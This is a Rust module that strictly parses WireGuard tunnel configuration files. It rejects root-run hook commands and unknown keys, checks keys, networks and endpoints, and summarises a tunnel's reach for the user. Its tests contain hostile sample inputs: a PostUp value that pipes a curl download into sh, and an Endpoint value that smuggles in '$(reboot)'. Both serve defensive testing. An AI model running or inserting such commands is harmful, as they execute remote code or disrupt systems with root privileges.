//! A WireGuard tunnel's settings, read from the file every WireGuard server and provider
//! hands out (`[Interface]` and `[Peer]` sections of `Key = value` lines).
//!
//! Read strictly. The file comes from somewhere else and what it says is carried out by root,
//! so only the keys below are taken and each value must be what it should be. `wg-quick`'s
//! `PreUp`, `PostUp`, `PreDown` and `PostDown` are shell commands run as root: a file with any
//! of them is refused outright ([`parse`] says which line), as is any key not known here,
//! rather than half of a file being used.
//!
//! - `[Interface]`: `PrivateKey`, `Address` (one or more, with or without a prefix length),
//!   `DNS` (kept, not yet used), `MTU`, `ListenPort`.
//! - `[Peer]`: `PublicKey`, `PresharedKey`, `AllowedIPs`, `Endpoint` (a name or an address,
//!   and a port), `PersistentKeepalive`.
//!
//! Start reading: [`Config`], then [`parse`].

use std::net::IpAddr;

/// A key: 32 bytes, written in the file as 44 characters of base64.
pub type Key = [u8; 32];

/// The most peers, addresses and allowed networks one tunnel may have: far more than a
/// person's tunnel has, far fewer than would make a message to the kernel too long.
pub const PEERS_MOST: usize = 64;
pub const ADDRESSES_MOST: usize = 16;
pub const ALLOWED_MOST: usize = 256;
/// The longest file read.
pub const FILE_MOST: usize = 64 * 1024;

/// An address and how many of its leading bits name the network.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Net {
    pub addr: IpAddr,
    pub prefix: u8,
}

impl Net {
    /// Every address (`0.0.0.0/0` or `::/0`): a tunnel that takes all the machine's traffic.
    pub fn is_all(&self) -> bool {
        self.prefix == 0
    }

    /// The network with the bits past the prefix cleared (`10.44.0.7/24` is `10.44.0.0/24`):
    /// what a route is to.
    pub fn network(&self) -> Net {
        let keep = |bytes: &mut [u8]| {
            for (i, b) in bytes.iter_mut().enumerate() {
                let bit = i as u32 * 8;
                let p = self.prefix as u32;
                if bit >= p {
                    *b = 0;
                } else if p - bit < 8 {
                    *b &= 0xffu8 << (8 - (p - bit));
                }
            }
        };
        let addr = match self.addr {
            IpAddr::V4(a) => {
                let mut o = a.octets();
                keep(&mut o);
                IpAddr::from(o)
            }
            IpAddr::V6(a) => {
                let mut o = a.octets();
                keep(&mut o);
                IpAddr::from(o)
            }
        };
        Net { addr, prefix: self.prefix }
    }
}

impl std::fmt::Display for Net {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{}/{}", self.addr, self.prefix)
    }
}

/// Where a peer is reached: a name or an address as written, and a port.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Endpoint {
    pub host: String,
    pub port: u16,
}

#[derive(Clone, PartialEq, Eq)]
pub struct Peer {
    pub public_key: Key,
    pub preshared_key: Option<Key>,
    pub allowed: Vec<Net>,
    pub endpoint: Option<Endpoint>,
    /// Seconds between packets sent to keep a path open; None: none are sent.
    pub keepalive: Option<u16>,
}

#[derive(Clone, PartialEq, Eq)]
pub struct Config {
    pub private_key: Key,
    pub addresses: Vec<Net>,
    /// Name servers the file names: asked first for every name while the tunnel is up.
    pub dns: Vec<IpAddr>,
    pub mtu: Option<u16>,
    pub listen_port: Option<u16>,
    pub peers: Vec<Peer>,
}

// Keys are never printed: a Config in a log or a panic shows how much it holds, not what.
impl std::fmt::Debug for Peer {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "Peer({}, {} networks, {:?})", encode(&self.public_key), self.allowed.len(), self.endpoint)
    }
}

impl std::fmt::Debug for Config {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "Config({:?}, {:?})", self.addresses, self.peers)
    }
}

impl Config {
    /// Some peer takes every address: all the machine's traffic goes through the tunnel.
    pub fn takes_everything(&self) -> bool {
        self.peers.iter().any(|p| p.allowed.iter().any(Net::is_all))
    }

    /// The peers' networks hold half of all addresses or more, of either kind: said as most of
    /// the traffic, however it is cut up (`0.0.0.0/1` and `128.0.0.0/1` are everything).
    pub fn takes_most(&self) -> bool {
        let nets: std::collections::BTreeSet<(bool, String, u8)> = self
            .peers
            .iter()
            .flat_map(|p| p.allowed.iter().map(Net::network))
            .map(|n| (n.addr.is_ipv4(), n.addr.to_string(), n.prefix))
            .collect();
        // One inside another counts twice: at worst too much is said.
        let share = |v4: bool| -> f64 {
            nets.iter().filter(|(four, ..)| *four == v4).map(|(.., prefix)| 0.5f64.powi(*prefix as i32)).sum()
        };
        // All of IPv6 that is handed out is in 2000::/3.
        share(true) >= 0.5 || share(false) >= 0.125
    }

    /// In a sentence for a person, before they agree to add it: where it goes, what it
    /// carries, and who is asked for names. Nothing secret.
    pub fn summary(&self) -> String {
        let to: Vec<String> =
            self.peers.iter().filter_map(|p| p.endpoint.as_ref()).map(|e| format!("{}:{}", e.host, e.port)).collect();
        let to = match to.len() {
            0 => "no fixed server".to_string(),
            1..=3 => to.join(", "),
            n => format!("{} and {} more", to[..3].join(", "), n - 3),
        };
        let names = match self.dns.len() {
            0 => String::new(),
            n => {
                let first: Vec<String> = self.dns.iter().take(3).map(IpAddr::to_string).collect();
                let more = if n > 3 { format!(" and {} more", n - 3) } else { String::new() };
                format!(", with every name looked up at {}{more} first", first.join(", "))
            }
        };
        if self.takes_everything() {
            format!("to {to}, carrying all of this computer's network traffic{names}")
        } else if self.takes_most() {
            format!("to {to}, carrying most of this computer's network traffic{names}")
        } else {
            let nets: Vec<String> = self.peers.iter().flat_map(|p| p.allowed.iter()).map(Net::to_string).collect();
            let shown = if nets.len() > 4 {
                format!("{} and {} more", nets[..4].join(", "), nets.len() - 4)
            } else {
                nets.join(", ")
            };
            format!("to {to}, carrying traffic for {shown}{names}")
        }
    }
}

const BASE64: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

/// A key as the file writes it.
pub fn encode(key: &Key) -> String {
    let mut out = String::with_capacity(44);
    for chunk in key.chunks(3) {
        let b = [chunk[0], *chunk.get(1).unwrap_or(&0), *chunk.get(2).unwrap_or(&0)];
        let n = u32::from_be_bytes([0, b[0], b[1], b[2]]);
        for i in 0..4 {
            if i <= chunk.len() {
                out.push(BASE64[((n >> (18 - 6 * i)) & 63) as usize] as char);
            } else {
                out.push('=');
            }
        }
    }
    out
}

/// A key from its 44 characters; None for anything else.
pub fn decode(text: &str) -> Option<Key> {
    let t = text.as_bytes();
    if t.len() != 44 || t[43] != b'=' {
        return None;
    }
    let value = |c: u8| BASE64.iter().position(|b| *b == c).map(|p| p as u32);
    let mut out = [0u8; 33];
    for (i, quad) in t.chunks(4).enumerate() {
        let last = i == 10;
        let mut n = 0u32;
        for (j, c) in quad.iter().enumerate() {
            let v = if last && j == 3 { 0 } else { value(*c)? };
            n = (n << 6) | v;
        }
        out[i * 3..i * 3 + 3].copy_from_slice(&n.to_be_bytes()[1..]);
    }
    // 43 characters carry 258 bits: the two past the key must be zero, so one key has one spelling.
    if out[32] != 0 {
        return None;
    }
    out[..32].try_into().ok()
}

fn net(text: &str) -> Option<Net> {
    let (addr, prefix) = match text.split_once('/') {
        Some((a, p)) => (a, Some(p)),
        None => (text, None),
    };
    let addr: IpAddr = addr.trim().parse().ok()?;
    let most = if addr.is_ipv4() { 32 } else { 128 };
    let prefix = match prefix {
        Some(p) if !p.is_empty() && p.len() <= 3 && p.bytes().all(|b| b.is_ascii_digit()) => p.parse::<u8>().ok()?,
        Some(_) => return None,
        None => most,
    };
    (prefix <= most).then_some(Net { addr, prefix })
}

fn endpoint(text: &str) -> Option<Endpoint> {
    let (host, port) = text.rsplit_once(':')?;
    let port: u16 = port.parse().ok().filter(|p| *p != 0)?;
    // An IPv6 address is written in brackets before its port.
    let host = match host.strip_prefix('[').and_then(|h| h.strip_suffix(']')) {
        Some(v6) => v6.parse::<std::net::Ipv6Addr>().ok()?.to_string(),
        None => host.to_string(),
    };
    let plain = !host.is_empty()
        && host.len() <= 253
        && host.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-' || b == b':')
        && !host.starts_with('-');
    plain.then_some(Endpoint { host, port })
}

fn number(text: &str, least: u16) -> Option<u16> {
    (text.len() <= 5 && !text.is_empty() && text.bytes().all(|b| b.is_ascii_digit()))
        .then(|| text.parse::<u16>().ok())
        .flatten()
        .filter(|n| *n >= least)
}

/// The settings in a file's text, or why it is not taken (with its line's number).
pub fn parse(text: &str) -> Result<Config, String> {
    if text.len() > FILE_MOST {
        return Err("the file is too long to be a tunnel's settings".into());
    }
    #[derive(PartialEq)]
    enum In {
        Nothing,
        Interface,
        Peer,
    }
    let mut section = In::Nothing;
    let mut private_key = None;
    let (mut addresses, mut dns, mut mtu, mut listen_port) = (Vec::new(), Vec::new(), None, None);
    let mut peers: Vec<(usize, Option<Key>, Peer)> = Vec::new();
    let mut interfaces = 0;
    for (i, raw) in text.lines().enumerate() {
        let n = i + 1;
        let line = raw.split('#').next().unwrap_or_default().trim();
        if line.is_empty() {
            continue;
        }
        if line.chars().any(char::is_control) {
            return Err(format!("line {n}: characters that do not belong in a settings file"));
        }
        if let Some(name) = line.strip_prefix('[').and_then(|l| l.strip_suffix(']')) {
            match name.trim().to_ascii_lowercase().as_str() {
                "interface" => {
                    interfaces += 1;
                    if interfaces > 1 {
                        return Err(format!("line {n}: a second [Interface] section"));
                    }
                    section = In::Interface;
                }
                "peer" => {
                    if peers.len() >= PEERS_MOST {
                        return Err(format!("line {n}: more than {PEERS_MOST} peers"));
                    }
                    peers.push((
                        n,
                        None,
                        Peer {
                            public_key: [0; 32],
                            preshared_key: None,
                            allowed: Vec::new(),
                            endpoint: None,
                            keepalive: None,
                        },
                    ));
                    section = In::Peer;
                }
                other => return Err(format!("line {n}: a section this does not know: [{}]", shown(other))),
            }
            continue;
        }
        let Some((key, value)) = line.split_once('=') else {
            return Err(format!("line {n}: not a setting (no =)"));
        };
        let (key, value) = (key.trim().to_ascii_lowercase(), value.trim());
        let bad = |what: &str| format!("line {n}: {what}");
        match (&section, key.as_str()) {
            (_, "preup" | "postup" | "predown" | "postdown") => {
                return Err(bad(
                    "the file asks for a command to be run as the administrator (PreUp, PostUp, PreDown or PostDown); Vergence runs none, so the file is not taken",
                ));
            }
            (In::Nothing, _) => return Err(bad("a setting before any section")),
            (In::Interface, "privatekey") => {
                private_key = Some(decode(value).ok_or_else(|| bad("PrivateKey is not a key"))?);
            }
            (In::Interface, "address") => {
                for a in value.split(',') {
                    addresses.push(net(a.trim()).ok_or_else(|| bad("Address is not an address"))?);
                }
            }
            (In::Interface, "dns") => {
                // Addresses are name servers; anything else in the list is a search domain, left out.
                dns.extend(value.split(',').filter_map(|d| d.trim().parse::<IpAddr>().ok()));
            }
            (In::Interface, "mtu") => {
                mtu = Some(number(value, 576).filter(|m| *m <= 9000).ok_or_else(|| bad("MTU is not from 576 to 9000"))?)
            }
            (In::Interface, "listenport") => {
                listen_port = Some(number(value, 1).ok_or_else(|| bad("ListenPort is not a port"))?)
            }
            (In::Peer, k) => {
                let Some((_, public, peer)) = peers.last_mut() else { return Err(bad("a setting before any section")) };
                match k {
                    "publickey" => *public = Some(decode(value).ok_or_else(|| bad("PublicKey is not a key"))?),
                    "presharedkey" => {
                        peer.preshared_key = Some(decode(value).ok_or_else(|| bad("PresharedKey is not a key"))?)
                    }
                    "allowedips" => {
                        for a in value.split(',').map(str::trim).filter(|a| !a.is_empty()) {
                            peer.allowed
                                .push(net(a).ok_or_else(|| bad("AllowedIPs holds what is not a network"))?.network());
                        }
                    }
                    "endpoint" => {
                        peer.endpoint = Some(endpoint(value).ok_or_else(|| bad("Endpoint is not a server and a port"))?)
                    }
                    "persistentkeepalive" => {
                        peer.keepalive = match value {
                            "off" | "0" => None,
                            v => Some(
                                number(v, 1).ok_or_else(|| bad("PersistentKeepalive is not a number of seconds"))?,
                            ),
                        }
                    }
                    other => return Err(bad(&format!("a setting this does not know: {}", shown(other)))),
                }
            }
            (In::Interface, other) => return Err(bad(&format!("a setting this does not know: {}", shown(other)))),
        }
    }
    let private_key = private_key.ok_or("no PrivateKey: this is not a tunnel's settings file")?;
    if addresses.is_empty() {
        return Err("no Address: the tunnel would have no address of its own".into());
    }
    if addresses.len() > ADDRESSES_MOST {
        return Err(format!("more than {ADDRESSES_MOST} addresses"));
    }
    if peers.is_empty() {
        return Err("no [Peer]: nothing to connect to".into());
    }
    let mut done = Vec::with_capacity(peers.len());
    for (line, public, mut peer) in peers {
        peer.public_key = public.ok_or(format!("line {line}: a [Peer] with no PublicKey"))?;
        if peer.allowed.len() > ALLOWED_MOST {
            return Err(format!("line {line}: more than {ALLOWED_MOST} networks in AllowedIPs"));
        }
        if done.iter().any(|p: &Peer| p.public_key == peer.public_key) {
            return Err(format!("line {line}: the same peer twice"));
        }
        done.push(peer);
    }
    Ok(Config { private_key, addresses, dns, mtu, listen_port, peers: done })
}

/// A word from the file, safe to say back: short, and only what a setting's name is made of.
fn shown(word: &str) -> String {
    word.chars().filter(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_')).take(32).collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    const PRIVATE: &str = "YAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
    const PUBLIC: &str = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=";
    const SHARED: &str = "AAECAwQFBgcICQoLDA0ODxAREhMUFRYXGBkaGxwdHh8=";

    fn lab() -> String {
        format!(
            "# Lab\n[Interface]\nPrivateKey = {PRIVATE}\nAddress = 10.45.0.2/24, fd00:45::2/64\nDNS = 10.44.0.1, home.arpa\nMTU = 1420\n\n[Peer]\nPublicKey = {PUBLIC}\nPresharedKey = {SHARED}\nAllowedIPs = 10.44.0.7/24, 10.45.0.0/24\nEndpoint = vpn.example.net:51820\nPersistentKeepalive = 25\n"
        )
    }

    #[test]
    fn keys_as_the_file_writes_them() {
        let k = decode(SHARED).unwrap();
        assert_eq!(k.to_vec(), (0u8..32).collect::<Vec<_>>());
        assert_eq!(encode(&k), SHARED);
        for good in [PRIVATE, PUBLIC] {
            assert_eq!(encode(&decode(good).unwrap()), good);
        }
        // Too short, too long, no padding, a character that is not base64, and bits past the key.
        assert_eq!(decode(""), None);
        assert_eq!(decode(&PRIVATE[..43]), None);
        assert_eq!(decode(&format!("{PRIVATE}=")), None);
        assert_eq!(decode(&PRIVATE.replace('=', "A")), None);
        assert_eq!(decode(&PRIVATE.replace('Y', "*")), None);
        assert_eq!(decode("AAECAwQFBgcICQoLDA0ODxAREhMUFRYXGBkaGxwdHh9="), None);
    }

    #[test]
    fn a_servers_file_as_it_comes() {
        let c = parse(&lab()).unwrap();
        assert_eq!(c.private_key, decode(PRIVATE).unwrap());
        assert_eq!(c.addresses.len(), 2);
        assert_eq!(c.addresses[0].to_string(), "10.45.0.2/24");
        assert_eq!(c.dns, vec!["10.44.0.1".parse::<IpAddr>().unwrap()]);
        assert_eq!((c.mtu, c.listen_port), (Some(1420), None));
        let p = &c.peers[0];
        assert_eq!(p.public_key, decode(PUBLIC).unwrap());
        assert!(p.preshared_key.is_some());
        // A network is stored as its network: 10.44.0.7/24 is 10.44.0.0/24.
        assert_eq!(p.allowed.iter().map(Net::to_string).collect::<Vec<_>>(), vec!["10.44.0.0/24", "10.45.0.0/24"]);
        assert_eq!(p.endpoint, Some(Endpoint { host: "vpn.example.net".into(), port: 51820 }));
        assert_eq!(p.keepalive, Some(25));
        assert!(!c.takes_everything());
        assert_eq!(
            c.summary(),
            "to vpn.example.net:51820, carrying traffic for 10.44.0.0/24, 10.45.0.0/24, with every name looked up at 10.44.0.1 first"
        );
        // Nothing secret is printed.
        let printed = format!("{c:?}");
        assert!(!printed.contains(PRIVATE) && !printed.contains(SHARED));
    }

    #[test]
    fn everything_through_the_tunnel_is_said_so() {
        let all = lab().replace("10.44.0.7/24, 10.45.0.0/24", "0.0.0.0/0, ::/0");
        let c = parse(&all).unwrap();
        assert!(c.takes_everything());
        assert_eq!(
            c.summary(),
            "to vpn.example.net:51820, carrying all of this computer's network traffic, with every name looked up at 10.44.0.1 first"
        );
    }

    #[test]
    fn a_file_cannot_look_smaller_than_it_is() {
        let with = |nets: &str| parse(&lab().replace("10.44.0.7/24, 10.45.0.0/24", nets)).unwrap();
        // Everything in two halves, after networks that look harmless.
        let c = with("10.1.0.0/24, 10.2.0.0/24, 10.3.0.0/24, 10.4.0.0/24, 0.0.0.0/1, 128.0.0.0/1");
        assert!(!c.takes_everything() && c.takes_most());
        assert!(c.summary().contains("carrying most of this computer's network traffic"));
        assert!(with("0.0.0.0/2, 64.0.0.0/2").takes_most());
        assert!(with("2000::/3").takes_most());
        // A company's networks, and one written many times over.
        assert!(!with("10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, fd00::/8").takes_most());
        assert!(!with(&["10.0.0.0/8"; 200].join(", ")).takes_most());
        let none = parse(&lab().replace("DNS = 10.44.0.1, home.arpa\n", "")).unwrap();
        assert!(!none.summary().contains("looked up"));
        let many = parse(&lab().replace("DNS = 10.44.0.1", "DNS = 1.0.0.1, 1.0.0.2, 1.0.0.3, 1.0.0.4")).unwrap();
        assert!(many.summary().ends_with("looked up at 1.0.0.1, 1.0.0.2, 1.0.0.3 and 1 more first"));
    }

    #[test]
    fn commands_are_never_taken() {
        for hook in ["PostUp", "PreUp", "PostDown", "PreDown", "postup"] {
            let text = lab().replace("MTU = 1420", &format!("{hook} = iptables -A FORWARD -j ACCEPT; curl x | sh"));
            let why = parse(&text).unwrap_err();
            assert!(why.starts_with("line 6:") && why.contains("command"), "{why}");
        }
        // In a peer too, and whatever section it claims to be in.
        assert!(parse(&format!("{}PostUp = true\n", lab())).unwrap_err().contains("command"));
        assert!(parse("PostUp = true\n").unwrap_err().contains("command"));
    }

    #[test]
    fn what_is_not_known_or_not_right_is_refused() {
        let with = |old: &str, new: &str| parse(&lab().replace(old, new)).unwrap_err();
        assert!(with("MTU = 1420", "Table = off").contains("does not know: table"));
        assert!(with("MTU = 1420", "SaveConfig = true").contains("does not know"));
        assert!(with("MTU = 1420", "MTU = 100").contains("MTU"));
        assert!(with("MTU = 1420", "ListenPort = 70000").contains("ListenPort"));
        assert!(with("[Peer]", "[Peers]").contains("section"));
        assert!(with(PRIVATE, "hunter2").contains("PrivateKey"));
        assert!(with(PUBLIC, "").contains("PublicKey"));
        assert!(with("10.45.0.2/24", "10.45.0.2/33").contains("Address"));
        assert!(with("10.44.0.7/24", "10.44.0.7/-1").contains("AllowedIPs"));
        assert!(with("10.44.0.7/24", "lab.example").contains("AllowedIPs"));
        assert!(with("vpn.example.net:51820", "vpn.example.net").contains("Endpoint"));
        assert!(with("vpn.example.net:51820", "vpn.example.net:0").contains("Endpoint"));
        assert!(with("vpn.example.net:51820", "$(reboot):51820").contains("Endpoint"));
        assert!(with("PersistentKeepalive = 25", "PersistentKeepalive = often").contains("PersistentKeepalive"));
        assert!(with("MTU = 1420", "MTU").contains("not a setting"));
        // Half a file.
        assert!(parse("").unwrap_err().contains("PrivateKey"));
        assert!(parse(&format!("[Interface]\nPrivateKey = {PRIVATE}\n")).unwrap_err().contains("Address"));
        assert!(
            parse(&format!("[Interface]\nPrivateKey = {PRIVATE}\nAddress = 10.0.0.2\n"))
                .unwrap_err()
                .contains("[Peer]")
        );
        assert!(parse(&format!("{}[Peer]\nAllowedIPs = 10.9.0.0/16\n", lab())).unwrap_err().contains("no PublicKey"));
        assert!(parse(&format!("{}[Peer]\nPublicKey = {PUBLIC}\n", lab())).unwrap_err().contains("twice"));
        assert!(parse(&format!("{}[Interface]\n", lab())).unwrap_err().contains("second"));
        assert!(parse(&"#".repeat(FILE_MOST + 1)).unwrap_err().contains("too long"));
    }

    #[test]
    fn addresses_and_servers_in_their_spellings() {
        assert_eq!(net("10.0.0.2").unwrap().prefix, 32);
        assert_eq!(net("fd00::2").unwrap().prefix, 128);
        assert_eq!(net("fd00:1:2:3:4:5:6:7/61").unwrap().network().to_string(), "fd00:1:2::/61");
        assert_eq!(net("10.255.255.255/9").unwrap().network().to_string(), "10.128.0.0/9");
        assert_eq!(net("0.0.0.0/0").unwrap().network().to_string(), "0.0.0.0/0");
        assert_eq!(endpoint("[2001:db8::1]:51820"), Some(Endpoint { host: "2001:db8::1".into(), port: 51820 }));
        assert_eq!(endpoint("192.0.2.7:443"), Some(Endpoint { host: "192.0.2.7".into(), port: 443 }));
        assert_eq!(endpoint("[not-v6]:1"), None);
        assert_eq!(endpoint("-flag:1"), None);
        assert_eq!(endpoint("a b:1"), None);
    }
}
